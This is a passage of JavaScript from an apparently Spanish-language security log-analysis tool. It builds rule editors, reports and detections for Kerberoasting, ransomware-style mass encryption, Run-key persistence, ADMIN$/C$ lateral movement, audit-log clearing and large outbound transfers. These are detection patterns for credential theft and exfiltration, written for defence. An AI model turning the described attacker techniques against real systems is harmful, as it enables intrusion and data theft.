      <p class="muted small">Define condiciones sencillas. Cada regla crea sus propios hallazgos y se puede exportar a Sigma o KQL para usarla en otra herramienta.</p>
      <div class="grid-auto">
        <label class="field"><span>Nombre</span><input id="xrName" value="${e_(xDraft.name)}" placeholder="Ej.: PowerShell desde usuarios comunes"></label>
        <label class="field"><span>Criticidad</span><select id="xrSev">${['Crítico','Alto','Medio','Bajo'].map((s) => `<option ${s===xDraft.sev?'selected':''}>${s}</option>`).join('')}</select></label>
        <label class="field"><span>Mínimo de eventos</span><input id="xrMin" type="number" min="1" value="${xDraft.minCount}"></label>
        <label class="field"><span>Cumplir</span><select id="xrMode">${[['y','todas las condiciones (Y)'],['o','cualquiera de las condiciones (O)']].map(([v,l]) => `<option value="${v}" ${v===xDraft.mode?'selected':''}>${l}</option>`).join('')}</select></label>
        <label class="field"><span>Agrupar por</span><select id="xrGroup">${[['user','Usuario'],['ip','IP origen'],['host','Equipo']].map(([v,l]) => `<option value="${v}" ${v===xDraft.groupBy?'selected':''}>${l}</option>`).join('')}</select></label>
      </div>
      <h4>Condiciones (todas deben cumplirse)</h4>
      ${xDraft.conds.map((c, i) => `<div class="row start" data-style="margin-bottom:6px">
        <select data-xc="${i}" data-xf="field" aria-label="Campo de la condición ${i + 1}">${Object.entries(RULE_FIELDS).map(([v,l]) => `<option value="${v}" ${v===c.field?'selected':''}>${l}</option>`).join('')}</select>
        <select data-xc="${i}" data-xf="op" aria-label="Operador de la condición ${i + 1}">${Object.entries(RULE_OPS).map(([v,l]) => `<option value="${v}" ${v===c.op?'selected':''}>${l}</option>`).join('')}</select>
        <input data-xc="${i}" data-xf="value" value="${e_(c.value)}" placeholder="valor" aria-label="Valor de la condición ${i + 1}">
        <button class="ghost sm" data-xdel="${i}" type="button">Quitar</button></div>`).join('')}
      <div class="row start"><button class="ghost sm" id="xrAddC" type="button">+ Condición</button><button class="ghost sm" id="xrTest" type="button">▶ Probar regla</button><button class="btn sm" id="xrSave" type="button">Guardar regla y re-analizar</button></div>
      <h4>Reglas guardadas (${rules.length})</h4>
      ${rules.map((r, i) => `<div class="row" data-style="border-bottom:1px solid var(--line2);padding:6px 0"><div><b>${e_(r.name)}</b> <span class="badge ${e_(r.sev)}">${e_(r.sev)}</span> ${r.enabled===false?'<span class="muted small">(desactivada)</span>':''}<div class="muted small">${e_(describeRule(r))}</div></div>
        <div class="row start"><button class="ghost sm" data-xtog="${i}" type="button">${r.enabled===false?'Activar':'Desactivar'}</button><button class="ghost sm" data-xsig="${i}" type="button">Sigma</button><button class="ghost sm" data-xkql="${i}" type="button">KQL</button><button class="ghost sm danger" data-xrm="${i}" type="button">Eliminar</button></div></div>`).join('') || '<span class="muted">Sin reglas todavía.</span>'}
      <pre id="xrOut" hidden></pre>
    </div>
    <div class="card"><h2>Plantilla del informe (Word)</h2>
      <p class="muted small">Personaliza el informe que se descarga en Word (.doc). Se guarda en este navegador.</p>
      <div class="grid-auto">
        <label class="field"><span>Nombre de la entidad</span><input id="xtEnt" value="${e_(tpl.entidad)}" placeholder="Ej.: nombre de tu institución"></label>
        <div class="field"><span>Idioma del informe</span><p class="muted small">Sigue el idioma de la interfaz (selector de idioma arriba). Así el informe, el PDF y el CSV quedan en el mismo idioma que la página.</p></div>
        <label class="field"><span>Logo (opcional, máx. 300 KB)</span><input id="xtLogo" type="file" accept="image/png,image/jpeg,image/svg+xml"></label>
      </div>
      <div class="row start" data-style="margin-top:8px">${Object.entries(TPL_SEC).map(([k,l]) => `<label class="row start small"><input type="checkbox" data-xs="${k}" ${tpl.secciones[k]?'checked':''}> ${l}</label>`).join('')}</div>
      <div class="row start" data-style="margin-top:10px"><button class="btn sm" id="xtWord" type="button">⬇ Descargar Word (.doc)</button><button class="ghost sm" id="xtClearLogo" type="button">Quitar logo</button></div>
    </div>`;
  bindExtras(box);
  auditVerify().then((r) => { const el = $('xAuditState'); if (!el) return; el.innerHTML = r.ok ? `✔ Cadena verificada: ${r.total} entrada(s)${r.legacy ? `, ${r.legacy} anterior(es) sin cadena` : ''}${r.imported ? `, ${r.imported} importada(s) sin verificar` : ''}.` : `⚠ Cadena alterada desde la entrada ${r.firstBad + 1}. Revisa la bitácora.`; });
}
const NOTE_AUDIT_AT = {};
function auditNote(key, label){
  const now = Date.now();
  if (NOTE_AUDIT_AT[key] && now - NOTE_AUDIT_AT[key] < 300000) return;
  NOTE_AUDIT_AT[key] = now;
  auditLog('Nota editada', label);
}
function renderGuia(){
  const box = $('guiaBox'); if (!box) return;
  if (!analyzed) { box.innerHTML = ''; return; }
  if (!INCIDENTS.length) { box.innerHTML = '<div class="ok-box">El análisis no formó incidentes con las reglas actuales. Revisa el Explorador para confirmar.</div>'; return; }
  const top = INCIDENTS[0], pa = prioritizedActions();
  box.innerHTML = `<div class="card"><h2>Resumen en 4 pasos</h2>
    <ol data-style="line-height:1.6;padding-left:20px">
      <li><b>Qué encontramos:</b> ${esc(execSummaryText())}</li>
      <li><b>Lo más urgente:</b> ${esc(plainIncidentTitle(top))} (criticidad ${esc(top.sev)}). ${esc(decide(top).accion)}</li>
      <li><b>Qué hacer ahora:</b><ul>${pa.now.map((x) => `<li>${esc(x)}</li>`).join('')}</ul></li>
      <li><b>Compartir:</b> descarga el informe en Word o revisa cada incidente con sus evidencias.</li>
    </ol>
    <div class="row start"><button class="btn sm" id="guiaInc" type="button">Ver incidentes</button><button class="ghost sm" id="guiaWord" type="button">Descargar Word</button><button class="ghost sm" id="guiaMitre" type="button">Ver mapa de ataque</button><button class="ghost sm" id="guiaHoja" type="button">Hoja para directivos</button></div></div>`;
  $('guiaInc').onclick = () => showTab('inc');
  $('guiaWord').onclick = exportWord;
  $('guiaMitre').onclick = () => showTab('mitre');
  $('guiaHoja').onclick = openHoja;
}
/* ---------- v17: explicación simple, confianza, hoja para directivos ---------- */
function confianzaDe(f){
  if (['Comportamiento periódico', 'Posible exfiltración', 'Otras anomalías'].includes(f.cat)) return 'Indirecta';
  if (['Fuerza bruta', 'Escalamiento', 'Comandos y procesos'].includes(f.cat) && f.evidenceTotal) return 'Directa';
  return 'Media';
}
/* ---------- Narrativa, decisiones, plan y resumen: un solo código para los dos idiomas (textos en js/i18n-catalog.js) ---------- */
const langOf = (lang) => (lang === 'en' || lang === 'es' ? lang : (isUiEn() ? 'en' : 'es'));
const sevTxt = (lang, s) => (langOf(lang) === 'en' ? (I18N.en.sevs[s] || s) : s);
function decide(inc, lang) {
  const L = langOf(lang), tac = new Set(inc.findings.map((f) => f.tactic));
  if (inc.sev === 'Crítico') return { nivel: tk('decide.crit.nivel', null, L), accion: tk('decide.crit.accion', null, L), confianza: tk(inc.hasSuccess ? 'conf.alta' : 'conf.media', null, L) };
  if (tac.has('Lateral Movement')) return { nivel: tk('decide.lat.nivel', null, L), accion: tk('decide.lat.accion', null, L), confianza: tk('conf.media', null, L) };
  if (inc.sev === 'Alto') return { nivel: tk('decide.alto.nivel', null, L), accion: tk('decide.alto.accion', null, L), confianza: tk('conf.media', null, L) };
  return { nivel: tk('decide.bajo.nivel', null, L), accion: tk('decide.bajo.accion', null, L), confianza: tk('conf.baja', null, L) };
}
function narrativa(inc, lang) {
  const L = langOf(lang);
  const rango = inc.t0 && inc.t1 ? tk('narr.range', { from: fmt(inc.t0), to: fmt(inc.t1) }, L) : tk('narr.nodates', null, L);
  const ext = inc.ips.filter((ip) => !isPrivate(ip)), int = inc.ips.filter((ip) => isPrivate(ip));
  const origen = ext.length ? tk('narr.ext', { ips: ext.slice(0, 3).join(', ') }, L) : int.length ? tk('narr.int', { ips: int.slice(0, 3).join(', ') }, L) : tk('narr.noorigin', null, L);
  const users = inc.users.length ? inc.users.slice(0, 4).join(', ') : tk('narr.users_none', null, L);
  const hosts = inc.hosts.slice(0, 5).join(', ') || tk('narr.hosts_none', null, L);
  let t = tk(L === 'en' ? 'narr.en.main' : 'narr.es.main', { range: rango, findings: inc.findings.length, events: inc.eventCount, users, origin: origen, hosts }, L);
  t += tk('narr.seq', { seq: inc.tactics.join(' → ') || tk('narr.tac_none', null, L) }, L);
  t += tk(inc.hasSuccess ? 'narr.success' : 'narr.nosuccess', null, L);
  return t;
}
function remediacion(inc, lang) {
  const L = langOf(lang), PL = L === 'en' ? PLAN_EN : PLAN;
  const cats = uniq(inc.findings.map((f) => f.cat));
  const pl = (c) => PL[c] || {};
  return {
    contener: uniq([decide(inc, L).accion, ...(inc.hasSuccess ? [tk('rem.revoke', null, L)] : []), ...cats.map((c) => pl(c).c).filter(Boolean)]),
    investigar: uniq([...cats.map((c) => pl(c).i).filter(Boolean), ...inc.findings.map((f) => (L === 'en' ? findingEn(f).accion : f.accion)).filter(Boolean)]),
    prevenir: uniq([...cats.map((c) => pl(c).r).filter(Boolean), tk('rem.preserve', null, L)])
  };
}
function planFases(inc, lang) {
  const L = langOf(lang), r = remediacion(inc, L);
  return [
    [tk('phase.contain', null, L), r.contener],
    [tk('phase.evidence', null, L), [tk('ph.ev1', null, L), tk('ph.ev2', null, L)].concat(inc.hasSuccess ? [tk('ph.ev3', null, L)] : [])],
    [tk('phase.invest', null, L), r.investigar],
    [tk('phase.recover', null, L), [tk('ph.rec1', null, L), tk('ph.rec2', null, L)]],
    [tk('phase.prevent', null, L), r.prevenir.concat([tk('ph.doc', null, L)])]
  ];
}
/* Reglas de título: patrón del título de detección → clave del catálogo. */
const TITLE_RULES = [
  [/^Ráfaga de fallos desde/i, 'rafaga_ip'], [/^Ráfaga de fallos contra/i, 'rafaga_cuenta'], [/^Posible password spray/i, 'spray'],
  [/^Origen .* usado por/i, 'origen'], [/^Inicios fuera de horario/i, 'horario'], [/^Cambios de privilegios/i, 'privilegios'],
  [/^Usuario .* con sesiones/i, 'usuario'], [/^IP con actividad repetida/i, 'ip_repetida'], [/^Picos de actividad fuera de horario/i, 'picos'],
  [/^Volumen anómalo de eventos/i, 'volumen']
];
function plainIncidentTitle(inc, lang) {
  const L = langOf(lang), t = (inc && inc.title) || '';
  const hit = TITLE_RULES.find(([rx]) => rx.test(t));
  if (hit) return tk('title.' + hit[1], null, L);
  if (L === 'en') return (inc && inc.findings && inc.findings[0] && CAT_EN[inc.findings[0].cat]) || tk('title.fallback', null, L);
  return t;
}
function execSummaryText(lang) {
  const L = langOf(lang), top = INCIDENTS[0];
  const abiertos = INCIDENTS.filter((i) => estadoInc(i) === 'Abierto').length;
  const risk = sevTxt(L, generalRisk().general).toLowerCase();
  if (!top) return tk('sum.none', { events: fmtN(EVT.length), risk }, L);
  const when = top.t0 ? tk('sum.when_range', { from: fmt(top.t0), to: fmt(top.t1) }, L) : tk('sum.when_period', null, L);
  const title = L === 'en' ? incidentTitleEn(top) : plainIncidentTitle(top, 'es');
  if (L === 'en') return tk('sum.en', { events: fmtN(EVT.length), incidents: INCIDENTS.length, open: abiertos, title, when, risk }, L);
  return tk('sum.es', {
    events: fmtN(EVT.length), cases: plural(INCIDENTS.length, 'caso', 'casos'), open: abiertos, title, when,
    users: top.users.slice(0, 4).join(', ') || tk('sum.noacc', null, L),
    hosts: top.hosts.slice(0, 4).join(', ') || tk('sum.nohost', null, L),
    access: tk(top.hasSuccess ? 'sum.acc_yes' : 'sum.acc_no', null, L),
    sev: top.sev.toLowerCase()
  }, L);
}
function plainNarrative(inc, lang) {
  const L = langOf(lang);
  if (!inc) return tk('pn.none', null, L);
  if (L === 'en') return narrativa(inc, 'en');
  const when = inc.t0 ? tk('pn.range', { from: fmt(inc.t0), to: fmt(inc.t1) }, L) : tk('pn.period', null, L);
  const ordered = inc.tactics.slice().sort((a, b) => (TAC_ORDER[a] ?? 99) - (TAC_ORDER[b] ?? 99));
  const chain = ordered.map((t) => tacPlain(t)).join(' → ') || tk('pn.nochain', null, L);
  return `${when} se registraron ${plural(inc.findings.length, 'señal', 'señales')} y ${plural(inc.eventCount, 'evento', 'eventos')}. La secuencia observada fue: ${chain}. ${tk(inc.hasSuccess ? 'pn.success' : 'pn.nosuccess', null, L)}`;
}
function execBullets(lang) {
  const L = langOf(lang), top = INCIDENTS[0];
  if (!top) return [[tk('eb.result', null, L), tk('eb.none', null, L)]];
  const d = decide(top, L);
  const notidAcc = tk('eb.notid_acc', null, L), notidHost = tk('eb.notid_host', null, L);
  return [
    [tk('eb.what', null, L), `${plainIncidentTitle(top, L)}. ${plainNarrative(top, L)}`],
    [tk('eb.who', null, L), `${tk('eb.accounts', null, L)}: ${top.users.slice(0, 6).join(', ') || notidAcc}. ${tk('eb.hosts', null, L)}: ${top.hosts.slice(0, 6).join(', ') || notidHost}.`],
    [tk('eb.access_q', null, L), tk(top.hasSuccess ? 'eb.access_yes' : 'eb.access_no', null, L)],
    [tk('eb.first', null, L), `${d.nivel}. ${d.accion}`]
  ];
}
/* Envoltorios para el código que aún pide la versión en inglés por nombre. */
const decideEn = (inc) => decide(inc, 'en');
const narrativaEn = (inc) => narrativa(inc, 'en');
const remediacionEn = (inc) => remediacion(inc, 'en');
const planFasesEn = (inc) => planFases(inc, 'en');
const execSummaryTextEn = () => execSummaryText('en');
const plainIncidentTitleEn = (inc) => plainIncidentTitle(inc, 'en');
const execBulletsEn = () => execBullets('en');

function explicacionSimple(f){
  if (isUiEn()) return explicacionSimpleEn(f);
  const ip = (f.ips && f.ips[0]) || 'un origen';
  const map = {
    'Fuerza bruta': `Alguien intentó entrar muchas veces con contraseñas incorrectas desde ${ip}. Si alguno de esos intentos funcionó, la cuenta podría estar comprometida.`,
    'Inicio sospechoso': 'Hubo accesos a cuentas en horarios o desde orígenes poco habituales. Puede ser legítimo; hay que confirmarlo con el usuario.',
    'Escalamiento': 'Se otorgaron permisos de administrador a alguna cuenta. Si nadie lo autorizó, esa cuenta podría controlar más sistemas.',
    'Comandos y procesos': 'Se ejecutaron comandos que los atacantes suelen usar para tomar control o borrar respaldos. Hay que revisar el equipo.',
    'Movimiento lateral': 'Una misma cuenta se conectó a varios equipos en poco tiempo. Puede indicar que alguien se desplaza por la red.',
    'Comportamiento periódico': 'Un equipo se conecta a intervalos regulares. Puede ser un programa legítimo o uno malicioso que avisa a su controlador.',
    'Posible exfiltración': 'Una cuenta accedió o copió muchos más archivos de lo habitual. Hay que confirmar si era necesario.',
    'Otras anomalías': 'Se observó actividad fuera de lo normal. Requiere revisión.',
    'Kerberoasting': 'Se pidieron tickets de servicio con cifrado RC4. Un atacante los usa para intentar romper contraseñas de cuentas de servicio sin conexión. Hay que confirmar quién los pidió.',
    'Cifrado masivo de archivos': 'Muchos archivos cambiaron a una extensión de cifrado en pocos minutos en el mismo equipo. Es el patrón típico de ransomware: hay que aislar el equipo cuanto antes.',
    'Persistencia por clave Run': 'Se modificó una clave que ejecuta programas al iniciar sesión. Puede ser una instalación legítima o una forma de mantener el acceso.',
    'Acceso a recurso administrativo': 'Se accedió por red a recursos de administración (ADMIN$ o C$) de otros equipos. Las herramientas de movimiento lateral lo hacen; hay que confirmar que fue administración autorizada.',
    'Transferencia grande de salida': 'Un equipo envió una cantidad grande de datos a una dirección pública en una sola conexión. Puede ser una copia legítima o una fuga de información.',
    'Regla personalizada': `Se cumplió una regla definida por el equipo: ${f.title}.`
  };
  return map[f.cat] || f.desc || 'Requiere revisión.';
}
function openHoja(){
  if (!analyzed) { toast('Primero analiza un archivo.', 'warn'); return; }
  openModal('Hoja para directivos', hojaDirectivosHtml() + '<div class="row start" data-style="margin-top:10px"><button class="btn sm" type="button" data-print="1">Imprimir o guardar como PDF</button></div>');
}
function e_(s){ return esc(s); }
function fmtIso(iso){ const d = new Date(iso); return isNaN(d) ? String(iso) : fmt(d); }
function bindExtras(box){
  $('xCaseExp').onclick = caseExport;
  $('xCaseImp').onclick = () => $('xCaseFile').click();
  $('xCaseFile').onchange = (ev) => { const f = ev.target.files[0]; ev.target.value = ''; if (f) caseImport(f); };
  $('xrAddC').onclick = () => { xDraft.conds.push({ field:'action', op:'contiene', value:'' }); renderExtras(); };
  /* Prueba: aplica el borrador a los eventos cargados con la misma lógica que el análisis. No guarda la regla. */
  $('xrTest').onclick = () => {
    const conds = xDraft.conds.filter((c) => String(c.value).trim() !== '').map((c) => ({ ...c, value: String(c.value).trim() }));
    if (!conds.length) { toast('Agrega al menos una condición con valor.', 'warn'); return; }
    if (!ACTIVE.length) { toast('Analiza un archivo antes de probar la regla.', 'warn'); return; }
    const minCount = Math.max(1, parseInt($('xrMin').value, 10) || 1), groupBy = $('xrGroup').value;
    const rule = { name: ($('xrName').value || '').trim(), sev: $('xrSev').value, minCount, groupBy, mode: xDraft.mode, conds, enabled: true };
    const pred = compileRule(rule);
    const todas = ACTIVE.filter(pred);
    let evs = todas;
    const lineas = [];
    if (minCount > 1) {
      const g = {}; evs.forEach((e) => { const k = e[groupBy] || '?'; (g[k] = g[k] || []).push(e); });
      const grupos = Object.values(g).filter((a) => a.length >= minCount);
      evs = grupos.flat();
      lineas.push(`Coinciden ${fmtN(todas.length)} evento(s). Tras agrupar (mínimo ${minCount} por grupo): ${fmtN(evs.length)} evento(s) en ${fmtN(grupos.length)} grupo(s).`);
    } else {
      lineas.push(`Coinciden ${fmtN(todas.length)} evento(s) de ${fmtN(ACTIVE.length)} (${((todas.length / ACTIVE.length) * 100).toFixed(2)}%).`);
    }
    if (!evs.length) lineas.push('Sin coincidencias. Revisa el campo, el operador y el valor.');
    else {
      const top = (k) => { const c = {}; evs.forEach((e) => { if (e[k]) c[e[k]] = (c[e[k]] || 0) + 1; }); return Object.entries(c).sort((a, b) => b[1] - a[1]).slice(0, 8).map(([v, n]) => `${v} (${fmtN(n)})`).join(', ') || '—'; };
      lineas.push('Cuentas: ' + top('user'));
      lineas.push('IP de origen: ' + top('ip'));
      lineas.push('Equipos: ' + top('host'));
      if (evs.length / ACTIVE.length > 0.05 || evs.length >= 500) lineas.push('Aviso: la regla es amplia y puede generar muchos falsos positivos. Agrega condiciones o sube el mínimo de eventos.');
    }
    lineas.push('Esta prueba no guarda la regla.');
    const out = $('xrOut');
    out.hidden = false;
    out.textContent = lineas.join('\n');
  };
  $('xrSave').onclick = () => {
    xDraft.name = ($('xrName').value || '').trim(); xDraft.sev = $('xrSev').value; xDraft.minCount = Math.max(1, parseInt($('xrMin').value, 10) || 1); xDraft.groupBy = $('xrGroup').value;
    const conds = xDraft.conds.filter((c) => String(c.value).trim() !== '').map((c) => ({ ...c, value: String(c.value).trim() }));
    if (!xDraft.name) { toast('Escribe un nombre para la regla.', 'warn'); return; }
    if (!conds.length) { toast('Agrega al menos una condición con valor.', 'warn'); return; }
    const rules = rulesGet(); rules.push({ name:xDraft.name, sev:xDraft.sev, minCount:xDraft.minCount, groupBy:xDraft.groupBy, mode:xDraft.mode, conds, enabled:true });
    rulesSet(rules); auditLog('Regla guardada', xDraft.name);
    xDraft = { name:'', sev:'Medio', mode:'y', groupBy:'user', minCount:1, conds:[{ field:'proc', op:'contiene', value:'' }] };
    renderExtras(); if (RAW.length) analyze(); toast('Regla guardada.', 'ok');
  };
  box.querySelectorAll('[data-xdel]').forEach((b) => b.onclick = () => { xDraft.conds.splice(+b.dataset.xdel, 1); if (!xDraft.conds.length) xDraft.conds.push({ field:'proc', op:'contiene', value:'' }); renderExtras(); });
  box.querySelectorAll('[data-xtog]').forEach((b) => b.onclick = () => { const r = rulesGet(); const i = +b.dataset.xtog; if (r[i]) { r[i].enabled = r[i].enabled === false; rulesSet(r); auditLog('Regla ' + (r[i].enabled ? 'activada' : 'desactivada'), r[i].name); renderExtras(); if (RAW.length) analyze(); } });
  box.querySelectorAll('[data-xrm]').forEach((b) => b.onclick = () => { const r = rulesGet(); const i = +b.dataset.xrm; if (r[i] && confirm(`¿Eliminar la regla "${r[i].name}"?`)) { auditLog('Regla eliminada', r[i].name); r.splice(i, 1); rulesSet(r); renderExtras(); if (RAW.length) analyze(); } });
  const showOut = (txt) => { const o = $('xrOut'); o.textContent = txt; o.hidden = false; };
  box.querySelectorAll('[data-xsig]').forEach((b) => b.onclick = () => { const r = rulesGet()[+b.dataset.xsig]; if (r) showOut(ruleToSigma(r)); });
  box.querySelectorAll('[data-xkql]').forEach((b) => b.onclick = () => { const r = rulesGet()[+b.dataset.xkql]; if (r) showOut(ruleToKql(r)); });
  if (!box.dataset.bound) { box.dataset.bound = '1';
  box.addEventListener('input', (ev) => {
    const t = ev.target;
    if (t.id === 'xrName') xDraft.name = t.value;
    else if (t.id === 'xrMin') xDraft.minCount = +t.value || 1;
    else if (t.dataset.xc !== undefined && t.dataset.xf) { const c = xDraft.conds[+t.dataset.xc]; if (c) c[t.dataset.xf] = t.value; }
  });
  box.addEventListener('change', (ev) => {
    const t = ev.target;
    if (t.id === 'xrSev') xDraft.sev = t.value;
    else if (t.id === 'xrGroup') xDraft.groupBy = t.value;
    else if (t.id === 'xrMode') xDraft.mode = t.value;
    else if (t.dataset.xc !== undefined && t.dataset.xf) { const c = xDraft.conds[+t.dataset.xc]; if (c) { c[t.dataset.xf] = t.value; if (t.dataset.xf === 'field') renderExtras(); } }
    else if (t.id === 'xtEnt') tplSet({ entidad: t.value.trim() });
    else if (t.dataset.xs) { const s = tplGet().secciones; s[t.dataset.xs] = t.checked; tplSet({ secciones: s }); }
    else if (t.id === 'xtLogo') {
      const f = t.files[0]; if (!f) return;
      if (f.size > 300 * 1024) { toast('El logo supera 300 KB. Usa una imagen más pequeña.', 'warn', 6000); t.value = ''; return; }
      const fr = new FileReader(); fr.onload = () => { tplSet({ logo: String(fr.result) }); toast('Logo guardado en la plantilla.', 'ok'); };
      fr.readAsDataURL(f);
    }
  });
  }
  $('xtWord').onclick = exportWord;
  $('xtClearLogo').onclick = () => { tplSet({ logo: '' }); renderExtras(); };
}

/* ---------- v18: detecciones de auditoría, motivo de cierre, período relativo, consultas guardadas, líneas base ---------- */
function detectAuditEvents(list){
  const out = [];
  const clr = list.filter((e) => String(e.eid) === '1102' || /borr\w*.*(registro|log|auditor)|cleared.*(log|audit)|audit log.*cleared/i.test(`${e.action} ${e.detail}`));
  if (clr.length) out.push(mkFinding({
    cat:'Borrado de auditoría', tactic:'Stealth', mitre:['T1070.001'], sev:'Alto',
    title:'Se borró el registro de auditoría de Windows',
    desc:`${clr.length} evento(s) de borrado del registro de seguridad (Event ID 1102).`,
    justification:'Borrar el registro de auditoría es una táctica común para ocultar actividad. Puede hacerlo un administrador por mantenimiento, por eso debe confirmarse.',
    accion:'Confirmar con el administrador del equipo si el borrado fue planificado. Preservar los registros restantes y revisar quién inició la sesión.'
  }, clr));
  const svc = list.filter((e) => e.user && /(^svc[_\-.]|[_\-.]svc$|servicio|service)/i.test(e.user) && ['2', '10'].includes(String(e.logon)));
  if (svc.length) out.push(mkFinding({
    cat:'Cuenta de servicio interactiva', tactic:'Initial Access', mitre:['T1078.002'], sev:'Alto',
    title:'Cuenta de servicio con inicio de sesión interactivo',
    desc:`${svc.length} inicio(s) interactivo(s) (consola o escritorio remoto) de cuentas de servicio.`,
    justification:'Las cuentas de servicio se usan para procesos automáticos y no deberían iniciar sesión de forma interactiva. Es una señal frecuente de uso indebido de credenciales.',
    accion:'Confirmar qué persona o proceso usó la cuenta. Si no está justificado, cambiar su contraseña y limitar sus permisos.'
  }, svc));
  const pwd = list.filter((e) => ['4723', '4724'].includes(String(e.eid)) && e.ts && (e.ts.getHours() < CFG.horaInicio || e.ts.getHours() >= CFG.horaFin));
  if (pwd.length) out.push(mkFinding({
    cat:'Cambio de contraseña fuera de horario', tactic:'Persistence', mitre:['T1098'], sev:'Medio',
    title:'Cambios de contraseña fuera de horario laboral',
    desc:`${pwd.length} cambio(s) o restablecimiento(s) de contraseña fuera de ${CFG.horaInicio}:00–${CFG.horaFin}:00.`,
    justification:'Un cambio de contraseña fuera de horario puede ser mantenimiento urgente o un atacante que toma control de una cuenta. Debe validarse contra el proceso de soporte.',
    accion:'Verificar con mesa de ayuda que el cambio fue solicitado por el usuario o por soporte autorizado.'
  }, pwd));
  return out;
}
/* ---------- detecciones con los campos enc, file, reg, share y bytes ----------
   Mismos criterios y severidades que las reglas SL-ATT-027 a SL-ATT-031 (data/attack/rules.json). */
const IP_DESTINO = (e) => /^\d{1,3}(\.\d{1,3}){3}$/.test(String(e.dest || '').trim()) && !isPrivate(String(e.dest).trim());
function detectCampos(list) {
  const out = [];
  // SL-ATT-027: solicitud de ticket de servicio con RC4 (0x17). Kerberoasting (T1558.003).
  const rc4 = list.filter((e) => String(e.eid) === '4769' && /^0x0*17$/i.test(String(e.enc || '').trim()));
  if (rc4.length) out.push(mkFinding({
    cat: 'Kerberoasting', tactic: 'Credential Access', mitre: ['T1558.003'], sev: 'Alto',
    title: 'Solicitudes de ticket Kerberos con cifrado RC4',
    desc: `${rc4.length} solicitud(es) de ticket de servicio con RC4 (0x17) desde ${uniq(rc4.map((e) => e.user).filter(Boolean)).length} cuenta(s).`,
    justification: 'Kerberoasting pide tickets de cuentas de servicio cifrados con RC4 para intentar romper la contraseña sin conexión. Algunas aplicaciones antiguas todavía usan RC4, por eso debe confirmarse antes de concluir.',
    accion: 'Identificar la cuenta solicitante y los servicios pedidos. Si no es legítimo, cambiar la contraseña de las cuentas de servicio afectadas y migrarlas a AES.'
  }, rc4));
  // SL-ATT-028: 50 o más archivos con extensión de cifrado en 5 minutos en un mismo equipo. Impacto (T1486).
  const cifrados = list.filter((e) => /\.(locked|encrypted|crypt|enc)/i.test(String(e.file || '')));
  const porEquipo = new Map();
  cifrados.forEach((e) => { const h = hostOf(e) || 'equipo sin nombre'; if (!porEquipo.has(h)) porEquipo.set(h, []); porEquipo.get(h).push(e); });
  porEquipo.forEach((g, h) => {
    g.sort((a, b) => a.ts - b.ts);
    const v = maxWindow(g, 5 * 60000);
    if (v.best < 50) return;
    out.push(mkFinding({
      cat: 'Cifrado masivo de archivos', tactic: 'Impact', mitre: ['T1486'], sev: 'Crítico',
      title: `Cifrado masivo de archivos en ${h}`,
      desc: `${v.best} archivos con extensión de cifrado en 5 minutos en ${h} (${g.length} en total).`,
      justification: 'Muchos archivos renombrados con una extensión de cifrado en pocos minutos es el patrón típico de ransomware. Un respaldo o una herramienta de cifrado legítima puede generar algo parecido, pero no en esa cantidad.',
      accion: 'Aislar el equipo de la red de inmediato, preservar evidencia y revisar el proceso que creó los archivos. Verificar los respaldos antes de restaurar.'
    }, g.slice(v.start, v.end + 1)));
  });
  // SL-ATT-029: clave Run de inicio de sesión. Persistencia (T1547.001).
  const run = list.filter((e) => /currentversion[\\/]run/i.test(String(e.reg || '')));
  if (run.length) out.push(mkFinding({
    cat: 'Persistencia por clave Run', tactic: 'Persistence', mitre: ['T1547.001'], sev: 'Medio',
    title: 'Modificación de claves Run de Windows',
    desc: `${run.length} evento(s) sobre claves CurrentVersion\\Run, que ejecutan programas al iniciar sesión.`,
    justification: 'Las claves Run ejecutan un programa en cada inicio de sesión y son una forma común de mantener acceso. Muchos instaladores legítimos también las usan, por eso el hallazgo es medio.',
    accion: 'Revisar el programa al que apunta la clave. Si ninguna instalación aprobada lo explica, eliminar la entrada y revisar el proceso que la creó.'
  }, run));
  // SL-ATT-030: acceso a ADMIN$ o C$ por SMB (eventos 5140/5145). Movimiento lateral (T1021.002).
  const admin = list.filter((e) => ['5140', '5145'].includes(String(e.eid)) && /(^|[\\/])(admin\$|c\$)\s*$/i.test(String(e.share || '')));
  if (admin.length) out.push(mkFinding({
    cat: 'Acceso a recurso administrativo', tactic: 'Lateral Movement', mitre: ['T1021.002'], sev: 'Alto',
    title: 'Acceso a recursos administrativos por SMB (ADMIN$ o C$)',
    desc: `${admin.length} acceso(s) a ADMIN$ o C$ en ${uniq(admin.map(hostOf).filter(Boolean)).length} equipo(s).`,
    justification: 'ADMIN$ y C$ son recursos de administración. Herramientas de movimiento lateral como PsExec los usan para copiar y ejecutar programas en otros equipos. Los administradores también los usan, por eso debe confirmarse.',
    accion: 'Confirmar con el administrador que la cuenta y el origen están autorizados. Revisar los archivos copiados o ejecutados en los equipos de destino.'
  }, admin));
  // SL-ATT-031: transferencia de 50 MB o más hacia una IP pública. Exfiltración (T1041).
  const salida = list.filter((e) => e.bytes >= 50000000 && IP_DESTINO(e));
  if (salida.length) out.push(mkFinding({
    cat: 'Transferencia grande de salida', tactic: 'Exfiltration', mitre: ['T1041'], sev: 'Alto',
    title: 'Transferencia grande hacia una IP pública',
    desc: `${salida.length} conexión(es) de 50 MB o más hacia IP públicas. Volumen: ${fmtN(Math.round(salida.reduce((s, e) => s + e.bytes, 0) / 1048576))} MB.`,
    justification: 'Una sola conexión de 50 MB o más hacia una dirección pública puede ser una exfiltración por HTTP o por un canal de control. Las copias de seguridad en la nube y las subidas legítimas generan un patrón parecido.',
    accion: 'Identificar el destino y el proceso que envió los datos. Revisar si el equipo tuvo alertas previas y si el destino está autorizado.'
  }, salida));
  return out;
}
const esCierre = (estado) => /^(Cerrado|Falso positivo)$/.test(String(estado));
function pedirMotivo(estado){
  if (!esCierre(estado)) return '';
  const m = window.prompt(`Motivo para cerrar como "${estado}" (obligatorio):`, '');
  return (m || '').trim();
}
function savedQ(){ const v = lsGet('savedQ', []); return Array.isArray(v) ? v : []; }
/* Cobertura: técnicas ATT&CK y los campos canónicos que necesitan las reglas (js/coverage-data.js, generado desde rules.json). */
const L = (es, en) => (isUiEn() ? en : es);
const COV_LABEL = { parent: 'Proceso padre', protocolo: 'Protocolo' };
function coberturaCon(mapa) {
  const tiene = (c) => !!(mapa && mapa[c]);
  const porTecnica = new Map();
  COBERTURA_REGLAS.forEach((r) => {
    const falta = r.campos.filter((c) => !tiene(c));
    r.t.forEach((t) => { if (!porTecnica.has(t)) porTecnica.set(t, []); porTecnica.get(t).push({ ...r, falta }); });
  });
  return [...porTecnica.entries()].map(([t, reglas]) => {
    const completas = reglas.filter((r) => !r.falta.length);
